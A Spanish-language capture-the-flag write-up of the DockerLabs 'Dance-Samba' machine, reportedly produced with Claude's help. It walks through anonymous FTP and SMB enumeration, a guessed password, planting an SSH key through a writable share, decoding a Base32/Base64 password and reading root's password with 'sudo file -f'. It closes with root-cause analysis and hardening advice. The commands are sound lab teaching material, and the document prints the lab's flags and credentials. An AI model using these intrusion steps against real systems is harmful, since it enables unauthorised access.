# DockerLabs · Dance-Samba — Writeup

> **Nota de elaboración:** esta máquina se resolvió y se documentó **con la ayuda de Claude** (asistente de IA de Anthropic). Claude guió la metodología paso a paso, ayudó a interpretar cada resultado y redactó este documento a partir de las capturas reales de la sesión. Todos los comandos se ejecutaron en la Kali del autor contra el laboratorio local de DockerLabs.

| | |
|---|---|
| **Autor** | Roi Campos Parceiro |
| **Fecha** | 04/12/2026 |
| **Plataforma** | DockerLabs |
| **Máquina víctima** | `172.17.0.2` (contenedor Docker, Ubuntu 24.04) |
| **Máquina atacante** | Kali Linux 2026.2 (VirtualBox) |

---

## Resumen

La máquina expone FTP, SSH y Samba. El **FTP anónimo** contiene una nota que menciona a "Macarena" y su obsesión con "donald". La **sesión nula de SMB** permite enumerar el usuario `macarena` y un recurso compartido con su nombre. La pista resulta ser literalmente la contraseña de Samba (`macarena:donald`), y ese recurso es **el directorio personal del usuario con permiso de escritura**, lo que permite plantar una clave en `~/.ssh/authorized_keys` y entrar por SSH.

Ya dentro, la contraseña de sistema de macarena es distinta. Se encuentra en `/home/secret/hash`, un fichero legible por todos que no es un hash sino una cadena **Base32 → Base64** (`supersecurepassword`). Con ella, `sudo -l` muestra que macarena puede ejecutar **`/usr/bin/file` como root**. La opción `file -f` filtra el contenido de cualquier fichero en sus mensajes de error y revela `/opt/password.txt` → `root:rooteable2`. Con `su root` se obtiene **root**. La flag real está en `true_root.txt`; `root.txt` es un señuelo.

**Cadena de ataque:**

```text
nmap (21, 22, 139, 445) → FTP anónimo → nota.txt ("obsessed with donald")
→ SMB sesión nula → usuario macarena + share macarena
→ macarena:donald (SMB, READ/WRITE sobre su home)
→ authorized_keys por SMB → SSH como macarena (user flag)
→ /home/secret/hash: Base32 → Base64 → supersecurepassword
→ sudo -l: (ALL : ALL) /usr/bin/file
→ sudo file -f /opt/password.txt → root:rooteable2 → su root → root
```

**Flags:**

| Flag | Fichero | Valor |
|---|---|---|
| User | `/home/macarena/user.txt` | `ef65ad731de0ebabcb371fa3ad4972f1` |
| Root | `/root/true_root.txt` | `efb6984b9b0eb57451aca3f93c8ce6b7` |

---

## 1. Despliegue del laboratorio

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ sudo bash auto_deploy.sh dance-samba.tar
[sudo] password for kali:

  DOCKERLABS

Estamos desplegando la máquina vulnerable, espere un momento.

Máquina desplegada, su dirección IP es --> 172.17.0.2

Presiona Ctrl+C cuando termines con la máquina para eliminarla
```

![Despliegue correcto](capturas/00_despliegue_ok.png)

La máquina queda desplegada en `172.17.0.2`. La terminal del script debe quedarse abierta: al pulsar Ctrl+C se elimina el contenedor.

Por el nombre de la máquina es tentador suponer que la entrada será por Samba. Se trata como **hipótesis**, no como hecho: primero hay que ver qué puertos hay abiertos.

---

## 2. Reconocimiento

### 2.1 Conectividad y escaneo de puertos

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ping -c 1 172.17.0.2
PING 172.17.0.2 (172.17.0.2) 56(84) bytes of data.
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.058 ms

┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ sudo nmap -p- -sS --min-rate 5000 -n -Pn 172.17.0.2 -oG allPorts
Not shown: 65531 closed tcp ports (reset)
PORT    STATE SERVICE
21/tcp  open  ftp
22/tcp  open  ssh
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
MAC Address: 16:12:C0:3A:49:C7 (Unknown)
```

![Ping y escaneo de todos los puertos](capturas/01_ping_nmap_allports.png)

- **TTL=64**: probablemente Linux (es solo un indicio; el TTL se puede modificar).
- Cuatro puertos TCP abiertos: **FTP (21), SSH (22) y SMB (139/445)**.

### 2.2 Versiones y scripts por defecto

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ sudo nmap -sCV -p21,22,139,445 172.17.0.2 -oN targeted
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0              69 Aug 19  2024 nota.txt
22/tcp  open  ssh         OpenSSH 9.6p1 Ubuntu 3ubuntu13.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 a2:4e:66:7d:e5:2e:cf:df:54:39:b2:08:a9:97:79:21 (ECDSA)
|_  256 92:bf:d3:b8:20:ac:76:08:5b:93:d7:69:ef:e7:59:e1 (ED25519)
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

![nmap -sCV](capturas/02_nmap_sCV_targeted.png)

| Puerto | Servicio | Observación |
|---|---|---|
| 21 | vsftpd 3.0.5 | **Login anónimo permitido** y un fichero `nota.txt` de 69 bytes. Control y datos en texto plano. |
| 22 | OpenSSH 9.6p1 Ubuntu | Probable Ubuntu 24.04. Sin credenciales, de momento no aporta nada. |
| 139/445 | Samba smbd 4 | Firma SMB **habilitada pero no obligatoria**. |

Notas sobre la interpretación:

- **vsftpd 3.0.5 no tiene RCE conocido.** El backdoor famoso es el de la versión 2.3.4. El problema del FTP está en su **configuración** (acceso anónimo), no en su versión.
- **SMB sin firma obligatoria** es una debilidad real (permite ataques de relay NTLM), pero con una sola máquina en el escenario no es explotable. Se anota para las recomendaciones.
- La hipótesis del nombre se confirma solo a medias: **SMB está expuesto, pero eso no prueba que sea el vector de entrada**. La pista más concreta es el FTP anónimo.
- Se guarda la huella ED25519 del SSH (`92:bf:d3:b8:...`): se usará más adelante para verificar la identidad del servidor.

---

## 3. Enumeración sin credenciales

### 3.1 FTP anónimo

El primer intento falló por un error de uso: en el prompt `Name` se escribió `ls -la` en lugar del usuario, y el servidor respondió `530 Login incorrect` (ver [Anexo A](#anexo-a-incidencias-del-entorno)). Repetido correctamente:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ftp 172.17.0.2
Connected to 172.17.0.2.
220 (vsFTPd 3.0.5)
Name (172.17.0.2:kali): anonymous
331 Please specify the password.
Password:
230 Login successful.
ftp> ls -la
229 Entering Extended Passive Mode (|||22652|)
150 Here comes the directory listing.
drwxr-xr-x    2 0        0            4096 Aug 19  2024 .
drwxr-xr-x    2 0        0            4096 Aug 19  2024 ..
-rw-r--r--    1 0        0              69 Aug 19  2024 nota.txt
226 Directory send OK.
ftp> get nota.txt
226 Transfer complete.
69 bytes received in 00:00 (58.59 KiB/s)
ftp> bye
221 Goodbye.

┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ cat nota.txt

I don't know what to do with Macarena, she's obsessed with donald.
```

![Login FTP anónimo](capturas/08a_ftp_anonimo_login.png)

Se comprobó también con `wget`, que inicia sesión como anónimo automáticamente y descarga el mismo contenido:

![Nota y verificación con wget](capturas/08b_ftp_nota_wget.png)

- Solo hay `nota.txt`; `ls -la` confirma que no hay ficheros ocultos.
- La nota menciona a **Macarena** y una obsesión con **donald**. Por sí sola es solo una pista: hay que contrastarla con la enumeración de SMB.

### 3.2 SMB: recursos compartidos con sesión nula

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ smbclient -L //172.17.0.2 -N

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        macarena        Disk
        IPC$            IPC       IPC Service (9008a96f532f server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.
smbXcli_negprot_smb1_done: No compatible protocol selected by server.
Unable to connect with SMB1 -- no workgroup available
```

![smbclient -L](capturas/03_ftp_login_fallido_smbclient_L.png)

Hay un recurso compartido llamado **`macarena`**, el mismo nombre que aparece en la nota. El error final es normal: el servidor tiene SMB1 deshabilitado.

### 3.3 SMB: enumeración completa con enum4linux-ng

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ enum4linux-ng -A 172.17.0.2
```

**Servicios y dialectos:**

```console
[+] SMB is accessible on 445/tcp
[+] SMB over NetBIOS is accessible on 139/tcp
Supported dialects:
  SMB 1.0: false
  SMB 2.0.2: true
  SMB 2.1: true
  SMB 3.0: true
  SMB 3.1.1: true
SMB signing required: false
```

![enum4linux-ng: dialectos](capturas/04_enum4linux_target_dialects.png)

**Sesión nula, dominio y sistema operativo:**

```console
NetBIOS computer name: 9008A96F532F
[+] Server allows authentication via username '' and password ''
[+] Server allows authentication via username 'vnynqjom' and password ''
[+] Domain: WORKGROUP
[+] Domain SID: NULL SID
OS: Linux/Unix
OS version: '6.1'
Server type string: Wk Sv PrQ Unx NT SNT 9008a96f532f server (Samba, Ubuntu)
```

![enum4linux-ng: sesión nula y SO](capturas/05_enum4linux_domain_rpc_os.png)

- El nombre NetBIOS `9008A96F532F` es el ID del contenedor de Docker.
- El servidor acepta **sesión nula** (usuario y contraseña vacíos) y **acceso como invitado** con un usuario inventado.

**Usuarios, grupos y recursos compartidos:**

```console
[+] After merging user results we have 1 user(s) total:
'1000':
  username: macarena
  name: macarena
  acb: '0x00000010'
[+] Found 0 group(s) via 'enumdomgroups'
[*] Testing share macarena
[+] Mapping: DENIED, Listing: N/A
[*] Testing share print$
[+] Mapping: DENIED, Listing: N/A
```

![enum4linux-ng: usuarios y recursos](capturas/06_enum4linux_users_groups_shares.png)

**Política de contraseñas:**

```console
Domain password information:
  Password history length: None
  Minimum password length: 5
  Maximum password age: 49710 days (136 years) 6 hours 21 minutes
  - DOMAIN_PASSWORD_COMPLEX: false
Domain lockout information:
  Lockout threshold: None
```

![enum4linux-ng: política de contraseñas](capturas/07_enum4linux_policies.png)

Conclusiones de la enumeración:

- La sesión nula permite enumerar por RPC el usuario **`macarena`** (RID 1000).
- El recurso `macarena` existe pero **no es accesible de forma anónima** (`Mapping: DENIED`).
- La política de contraseñas es débil: mínimo 5 caracteres, **sin complejidad y sin bloqueo por intentos fallidos**. La fuerza bruta sería viable, pero queda como último recurso porque hay una pista sin probar.
- Dos fuentes independientes, la nota del FTP y la enumeración de SMB, apuntan a la misma usuaria. Eso da credibilidad a la pista: **hipótesis `macarena:donald`**.

> **Corrección del razonamiento:** en este punto se dedujo que "RID 1000 = primer usuario creado en Linux". Más adelante, `id` mostró que macarena tiene **uid 1001**. El RID que asigna Samba no tiene por qué coincidir con el UID del sistema.

---

## 4. Acceso a SMB con credenciales

### 4.1 Validación de la hipótesis

Se prueba la credencial con **un solo intento**, que hace poco ruido y además muestra los permisos sobre cada recurso compartido:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ netexec smb 172.17.0.2 -u macarena -p donald --shares
SMB  172.17.0.2  445  9008A96F532F  [*] Unix - Samba (name:9008A96F532F) (domain:9008A96F532F) (signing:False) (SMBv1:None) (Null Auth:True)
SMB  172.17.0.2  445  9008A96F532F  [+] 9008A96F532F\macarena:donald
SMB  172.17.0.2  445  9008A96F532F  [*] Enumerated shares
SMB  172.17.0.2  445  9008A96F532F  Share           Permissions     Remark
SMB  172.17.0.2  445  9008A96F532F  -----           -----------     ------
SMB  172.17.0.2  445  9008A96F532F  print$          READ            Printer Drivers
SMB  172.17.0.2  445  9008A96F532F  macarena        READ,WRITE
SMB  172.17.0.2  445  9008A96F532F  IPC$                            IPC Service (9008a96f532f server (Samba, Ubuntu))
```

![netexec: credenciales válidas](capturas/09_netexec_credenciales_validas.png)

- **`macarena:donald` es válida al primer intento.** No ha hecho falta fuerza bruta: la pista era la contraseña literal.
- macarena tiene **lectura y escritura** sobre el recurso `macarena`.

### 4.2 Contenido del recurso compartido

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ smbclient //172.17.0.2/macarena -U macarena
Password for [WORKGROUP\macarena]:
smb: \> ls
  .                                   D        0  Fri Dec  4 12:56:25 2026
  ..                                  D        0  Fri Dec  4 12:56:25 2026
  .cache                             DH        0  Mon Aug 19 12:40:39 2024
  .bash_history                       H        5  Mon Aug 19 13:26:02 2024
  .bash_logout                        H      220  Mon Aug 19 12:18:51 2024
  .bashrc                             H     3771  Mon Aug 19 12:18:51 2024
  user.txt                            N       33  Mon Aug 19 12:20:25 2024
  .profile                            H      807  Mon Aug 19 12:18:51 2024
```

![Login con smbclient](capturas/10_smbclient_macarena_login.png)

![Contenido del home por SMB](capturas/11_smbclient_ls_home.png)

- `.bashrc`, `.profile`, `.bash_logout` y `.cache` confirman que **el recurso compartido es el directorio personal (home) de macarena**.
- `user.txt` es accesible ya desde SMB, sin necesidad de shell.
- No existe la carpeta `.ssh`.
- **Detalle forense:** todos los ficheros son de agosto de 2024, pero el directorio raíz tiene fecha de hoy a las 12:56, la hora en que se ejecutó netexec. Lo más probable es que, para comprobar el permiso de escritura, netexec cree y borre un elemento temporal. Las herramientas de enumeración también dejan huella.

---

## 5. Acceso inicial por SSH

### 5.1 Por qué una clave y no la contraseña

Hay dos formas de obtener una shell:

1. **SSH con `macarena:donald`**: supone que la contraseña de Samba es la misma que la del sistema. Samba tiene su propia base de contraseñas, así que eso **no está garantizado**.
2. **Plantar una clave pública en `~/.ssh/authorized_keys`** a través de SMB: solo depende de tener escritura sobre el home, algo que ya está confirmado.

Se elige la segunda porque no depende de ninguna suposición. Más adelante se confirma que la primera **no habría funcionado**.

### 5.2 Descarga de ficheros y subida de la clave

En Kali se genera un par de claves:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ssh-keygen -t ed25519 -f ./macarena_key -N ""
Your identification has been saved in ./macarena_key
Your public key has been saved in ./macarena_key.pub
The key fingerprint is:
SHA256:04BhdWKBV1B0GzGr9uVX/CSQpyX0XWvHGzxGWETasqY kali@kali

┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ cp macarena_key.pub authorized_keys
```

En smbclient se descargan los ficheros de interés y se sube la clave:

```console
smb: \> get user.txt
getting file \user.txt of size 33 as user.txt
smb: \> get .bash_history
getting file \.bash_history of size 5 as .bash_history
smb: \> mkdir .ssh
smb: \> cd .ssh
smb: \.ssh\> put authorized_keys
putting file authorized_keys as \.ssh\authorized_keys
smb: \.ssh\> ls
  .                                   D        0  Fri Dec  4 13:16:32 2026
  ..                                  D        0  Fri Dec  4 13:16:21 2026
  authorized_keys                     A       91  Fri Dec  4 13:16:32 2026
```

![Descarga de ficheros y subida de authorized_keys](capturas/12_smb_get_flags_put_authorized_keys.png)

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ cat user.txt; echo; cat .bash_history
ef65ad731de0ebabcb371fa3ad4972f1

exit
```

![User flag y .bash_history](capturas/14_cat_user_flag_bash_history.png)

- **User flag:** `ef65ad731de0ebabcb371fa3ad4972f1`.
- `.bash_history` solo contiene `exit`: no aporta nada.

### 5.3 Aviso de cambio de identidad del servidor

El primer intento de conexión se detiene con un aviso de SSH:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ssh -i macarena_key macarena@172.17.0.2
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @
@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@
IT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!
The fingerprint for the ED25519 key sent by the remote host is
SHA256:E2ree6M/t88rkjQuPP57HBQYTuKfhK4x9szld2ruOL8.
Offending ECDSA key in /home/kali/.ssh/known_hosts:3
Host key verification failed.
```

![Aviso de host key cambiada](capturas/13_sshkeygen_host_key_changed.png)

La causa es conocida: **DockerLabs despliega todas las máquinas en 172.17.0.2**, y `known_hosts` guardaba la clave de máquinas anteriores. Aun así, este aviso no se ignora sin comprobarlo. Se verifica la huella por otro canal, comparándola con la que capturó nmap al principio:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ssh-keyscan -t ed25519 172.17.0.2 2>/dev/null | ssh-keygen -lf - -E md5
256 MD5:92:bf:d3:b8:20:ac:76:08:5b:93:d7:69:ef:e7:59:e1 172.17.0.2 (ED25519)
```

**Coincide con la huella de nmap** (`92:bf:d3:b8:...:59:e1`). Es la misma clave obtenida por dos vías distintas, así que se pueden borrar las entradas antiguas con seguridad y conectar:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ssh-keygen -f ~/.ssh/known_hosts -R 172.17.0.2
# Host 172.17.0.2 found: line 1
# Host 172.17.0.2 found: line 2
# Host 172.17.0.2 found: line 3
/home/kali/.ssh/known_hosts updated.

┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ssh -i macarena_key macarena@172.17.0.2
ED25519 key fingerprint is: SHA256:E2ree6M/t88rkjQuPP57HBQYTuKfhK4x9szld2ruOL8
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Welcome to Ubuntu 24.04 LTS (GNU/Linux 6.19.14+kali-amd64 x86_64)
Last login: Mon Aug 19 18:40:39 2024 from 172.17.0.1
macarena@9008a96f532f:~$
```

![Huella verificada y shell como macarena](capturas/15_hostkey_verificada_ssh_macarena.png)

**Acceso inicial conseguido como `macarena`.**

- El kernel `6.19.14+kali-amd64` es **el de la Kali anfitriona**: un contenedor comparte el kernel con el host. El "OS version 6.1" que dio enum4linux-ng era el valor que reporta Samba, no el kernel real. Por la misma razón, **los exploits de kernel quedan descartados**: afectarían al anfitrión, no a la víctima.

---

## 6. Escalada de privilegios

### 6.1 sudo con la contraseña de Samba

```console
macarena@9008a96f532f:~$ id; hostname
uid=1001(macarena) gid=1001(macarena) groups=1001(macarena),100(users)
9008a96f532f
macarena@9008a96f532f:~$ sudo -l
[sudo] password for macarena:
Sorry, try again.
[sudo] password for macarena:
Sorry, try again.
```

![sudo rechaza donald](capturas/16_id_sudo_donald_rechazada.png)

`sudo` rechaza `donald`: **la contraseña de Samba y la del sistema son distintas**. Esto confirma que el acceso por clave SSH fue la decisión correcta. Si se hubiera supuesto que la contraseña se reutilizaba, no se habría entrado.

### 6.2 Enumeración local

```console
macarena@9008a96f532f:~$ grep -E 'sh$' /etc/passwd
root:x:0:0:root:/root:/bin/bash
macarena:x:1001:1001:macarena,,,:/home/macarena:/bin/bash
macarena@9008a96f532f:~$ ls -la /home
drwxr-xr-x 2 root     root     4096 Aug 19  2024 ftp
drwx------ 1 macarena macarena 4096 Dec  4 19:16 macarena
drwxr-xr-x 2 root     root     4096 Aug 19  2024 secret
macarena@9008a96f532f:~$ find / -perm -4000 -type f 2>/dev/null
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/bin/chfn
/usr/bin/umount
/usr/bin/su
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/newgrp
/usr/bin/chsh
/usr/bin/mount
/usr/bin/sudo
macarena@9008a96f532f:~$ getcap -r / 2>/dev/null
macarena@9008a96f532f:~$ cat /etc/crontab; ls -la /etc/cron.d
...
```

![Usuarios, /home, SUID, capabilities y cron](capturas/17a_enum_passwd_home_suid_caps_cron.png)

```console
macarena@9008a96f532f:~$ ls -la /opt /srv /var/backups /tmp
/opt:
-rw------- 1 root root   16 Aug 19  2024 password.txt
/srv:
drwxr-xr-x 2 root ftp  4096 Aug 19  2024 ftp
/tmp:
drwxrwxrwt 1 root root 4096 Aug 19  2024 .
/var/backups:
drwxr-xr-x 2 root root 4096 Apr 22  2024 .
```

![/etc/cron.d, /opt, /srv, /tmp y /var/backups](capturas/17b_enum_crond_opt_srv_tmp_backups.png)

```console
macarena@9008a96f532f:~$ ps aux
USER  PID  ... COMMAND
root    1  ... /bin/sh -c service ssh start && service smbd start ...
root   15  ... sshd: /usr/sbin/sshd [listener] 0 of 10-100 startups
root   25  ... /usr/sbin/smbd -D
root   30  ... /usr/sbin/vsftpd /etc/vsftpd.conf
root   31  ... tail -f /dev/null
...
macarena@9008a96f532f:~$ find / -user macarena -not -path '/proc/*' -not -path '/home/macarena/*' 2>/dev/null
/home/macarena
/dev/pts/0
```

![Procesos y ficheros de macarena](capturas/17c_enum_ps_find_user.png)

| Comprobación | Resultado |
|---|---|
| Usuarios con shell | Solo `root` y `macarena`: no hay movimiento lateral posible, el siguiente salto es directo a root |
| SUID | Solo los binarios estándar de Ubuntu |
| Capabilities | Ninguna |
| Cron | Solo las entradas por defecto y, además, **no hay ningún demonio cron en ejecución** (`ps aux`), así que ninguna tarea programada se ejecutaría |
| /tmp, /var/backups | Vacíos |
| Ficheros de macarena fuera de su home | Ninguno |
| **`/home/secret`** | **Directorio de root legible por todos, sin usuario asociado** |
| **`/opt/password.txt`** | **16 bytes, solo legible por root (600)** |

Las dos últimas filas no son propias de una instalación por defecto. `/opt/password.txt` parece el objetivo, pero **encontrar el objetivo no es lo mismo que poder leerlo**: con los permisos actuales no es accesible. Se empieza por `/home/secret`.

> **Corrección del razonamiento:** tras ver `uid=1001` se supuso que existía otro usuario con uid 1000. `/etc/passwd` no muestra ninguno con shell. Un hueco en la numeración no permite concluir nada.

### 6.3 /home/secret: un "hash" que no es un hash

```console
macarena@9008a96f532f:~$ ls -la /home/secret
-rw-r--r-- 1 root root   49 Aug 19  2024 hash
macarena@9008a96f532f:~$ cat /home/secret/*
MMZVM522LBFHUWSXJYYWG3KWO5MVQTT2MQZDS6K2IE6T2===
```

![/home/secret/hash](capturas/18_home_secret_hash.png)

El fichero se llama `hash`, pero **no es un hash**:

- Solo usa letras mayúsculas y los dígitos del 2 al 7.
- Termina en relleno `===`.
- Tiene 48 caracteres, un múltiplo de 8.

Eso es **Base32**, una codificación. La diferencia importa: un hash es irreversible y, como mucho, se crackea; una codificación se deshace sin necesitar ninguna clave. Si se hubiera dado por bueno el nombre del fichero, el siguiente paso habría sido intentar crackear un hash que no existe.

```console
macarena@9008a96f532f:~$ cat /home/secret/hash | base32 -d; echo
c3VwZXJzZWN1cmVwYXNzd29yZA==
macarena@9008a96f532f:~$ cat /home/secret/hash | base32 -d | base64 -d; echo
supersecurepassword
```

La primera capa produce otra cadena con aspecto de **Base64** (alfabeto `A–Za–z0–9` y relleno `==`). La segunda capa da **`supersecurepassword`**. Dos capas de codificación no añaden ninguna seguridad.

**Comprobación de tamaños:** `supersecurepassword` tiene 19 caracteres, pero `/opt/password.txt` ocupa 16 bytes. **No puede ser su contenido.** Hipótesis: es la contraseña de sistema de macarena.

### 6.4 sudo: /usr/bin/file como root

```console
macarena@9008a96f532f:~$ sudo -l
[sudo] password for macarena:
Matching Defaults entries for macarena on 9008a96f532f:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User macarena may run the following commands on 9008a96f532f:
    (ALL : ALL) /usr/bin/file
```

![Decodificación y sudo -l](capturas/19_decode_base32_base64_sudo_l.png)

`supersecurepassword` es la contraseña de sistema de macarena: hipótesis confirmada. macarena puede ejecutar **`/usr/bin/file` como cualquier usuario, incluido root**, sin restricción de argumentos.

### 6.5 Lectura arbitraria con `file -f`

`file` no da una shell, pero su opción `-f` lee **una lista de nombres de fichero** desde otro fichero. Si se le pasa un fichero que no contiene rutas, `file` intenta abrir cada línea, falla y **escribe la línea tal cual en el mensaje de error**. Ejecutado con sudo, sirve para leer cualquier fichero del sistema. Esta técnica está documentada en GTFOBins.

Limitaciones: solo permite **leer** (no da shell ni permite escribir) y funciona bien con ficheros de texto cortos, no con binarios ni ficheros grandes.

```console
macarena@9008a96f532f:~$ sudo /usr/bin/file -f /opt/password.txt
root:rooteable2: cannot open `root:rooteable2' (No such file or directory)
```

- Contenido de `/opt/password.txt`: **`root:rooteable2`**.
- 15 caracteres más el salto de línea son **16 bytes**, exactamente el tamaño observado. La comprobación de tamaño del paso anterior se confirma ahora en sentido contrario.
- El formato es `usuario:contraseña`, así que la contraseña de root es `rooteable2`, sin el prefijo.

---

## 7. Root y flag

```console
macarena@9008a96f532f:~$ su root
Password:
su: Authentication failure
macarena@9008a96f532f:~$ su root
Password:
root@9008a96f532f:/home/macarena# id
uid=0(root) gid=0(root) groups=0(root)
root@9008a96f532f:/home/macarena# cat /root/*.txt
It's not that easy, first root.
efb6984b9b0eb57451aca3f93c8ce6b7
```

![su root](capturas/20_sudo_file_password_su_root.png)

El primer intento de `su` falló por un error al introducir la contraseña; el segundo, con `rooteable2`, da **root**. El plan B (leer `/etc/shadow` con la misma técnica y crackear el hash de root) no fue necesario.

`cat /root/*.txt` muestra dos líneas, pero al concatenar con un comodín no se sabe qué línea viene de qué fichero. Se comprueba antes de dar nada por bueno:

```console
root@9008a96f532f:/home/macarena# ls -la /root
-rw-r--r-- 1 root root   32 Aug 19  2024 root.txt
-rw-r--r-- 1 root root   33 Aug 19  2024 true_root.txt
root@9008a96f532f:/home/macarena# head /root/*.txt
==> /root/root.txt <==
It's not that easy, first root.

==> /root/true_root.txt <==
efb6984b9b0eb57451aca3f93c8ce6b7
```

![Flags de root](capturas/21_root_ls_head_flags.png)

- **`root.txt` es un señuelo.**
- **Root flag:** `efb6984b9b0eb57451aca3f93c8ce6b7` en `/root/true_root.txt`.

**Máquina comprometida como root.**

> **Lección:** es la segunda vez en esta máquina que un nombre de fichero engaña. Ni `hash` era un hash ni `root.txt` contenía la flag. **El nombre de un fichero no demuestra lo que contiene**: se verifica.

---

## 8. Análisis de la causa raíz

Ninguna vulnerabilidad por sí sola explica el compromiso. Es la **combinación** de varias:

1. **Fuga de información en un FTP anónimo**: una nota pública revela la pista de una contraseña.
2. **Sesión nula en SMB**: permite enumerar usuarios y recursos compartidos sin autenticarse.
3. **Contraseña trivial** (`donald`), deducible de la pista y presente en cualquier diccionario.
4. **Home completo compartido por SMB con escritura**: permite modificar `~/.ssh/authorized_keys` y convertir un acceso a ficheros en una shell.
5. **Credenciales guardadas en un fichero legible por todos** y solo "protegidas" con codificación Base32/Base64.
6. **Regla de sudo sobre un binario que permite leer cualquier fichero** (`file`).
7. **Contraseña de root en texto plano** en `/opt/password.txt`. Tenía permisos 600, pero la regla de sudo anulaba esa protección.

Cualquiera de los puntos 3, 4 o 6 corregido habría cortado la cadena en su tramo correspondiente.

---

## 9. Recomendaciones

| Prioridad | Medida |
|---|---|
| Alta | **Deshabilitar el FTP anónimo** (`anonymous_enable=NO`) o no publicar en él información interna. Sustituir FTP por SFTP. |
| Alta | **Deshabilitar sesiones nulas y acceso invitado en Samba** (`restrict anonymous = 2`, `map to guest = never`). |
| Alta | **No compartir el home completo con escritura.** Si hace falta compartir, usar una carpeta dedicada, sin dotfiles ni `.ssh`. |
| Alta | **Política de contraseñas real**: longitud mínima de 12, sin palabras de diccionario y con bloqueo tras intentos fallidos. |
| Alta | **No guardar credenciales en ficheros**, y menos codificadas (Base32 y Base64 no protegen nada) y legibles por todos. Usar un gestor de secretos. |
| Alta | **Revisar sudoers contra GTFOBins**: no conceder binarios que permitan leer o escribir ficheros arbitrarios (`file`, `less`, `tar`...). Si es imprescindible, restringir argumentos concretos. |
| Media | No almacenar contraseñas en claro aunque los permisos sean correctos (defensa en profundidad). |
| Media | Definir `AuthorizedKeysFile` en una ruta gestionada por root (por ejemplo `/etc/ssh/authorized_keys/%u`) para que nadie con escritura en un home pueda añadir claves. |
| Media | Bloquear el login con contraseña de root (`passwd -l root`) y administrar solo vía sudo con reglas mínimas. |
| Baja | **Exigir firma SMB** (`server signing = mandatory`) para prevenir ataques de relay. |

---

## Anexo A: incidencias del entorno

| Problema | Causa | Solución |
|---|---|---|
| FTP `530 Login incorrect` | Se escribió `ls -la` en el prompt `Name` en lugar del usuario | Usar `anonymous` y contraseña vacía |
| `grep: command not found` dentro de smbclient | `smb: \>` es el intérprete de smbclient, no una shell de Linux | Ejecutar comandos del sistema en otra pestaña |
| `enum4linux-ng: command not found` | No viene instalado | `sudo apt install enum4linux-ng` |
| `WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!` | Todas las máquinas de DockerLabs usan 172.17.0.2 | Verificar la huella y después `ssh-keygen -R 172.17.0.2` |
| `su: Authentication failure` | Error al introducir la contraseña | Introducir solo `rooteable2`, sin el prefijo `root:` |

Primer intento de FTP, con el usuario mal introducido:

```console
┌──(kali㉿kali)-[~/Desktop/dance-samba]
└─$ ftp 172.17.0.2
Connected to 172.17.0.2.
220 (vsFTPd 3.0.5)
Name (172.17.0.2:kali): ls -la
331 Please specify the password.
Password:
530 Login incorrect.
ftp: Login failed
```

---

## Referencias

- GTFOBins: `file` (lectura de ficheros con `-f`).
- Documentación de vsftpd (`anonymous_enable`) y Samba (`restrict anonymous`, `map to guest`, `server signing`).
- enum4linux-ng y NetExec (módulo `smb`, opción `--shares`).
- OpenSSH: `authorized_keys`, `StrictModes`, `AuthorizedKeysFile`, `ssh-keyscan`.
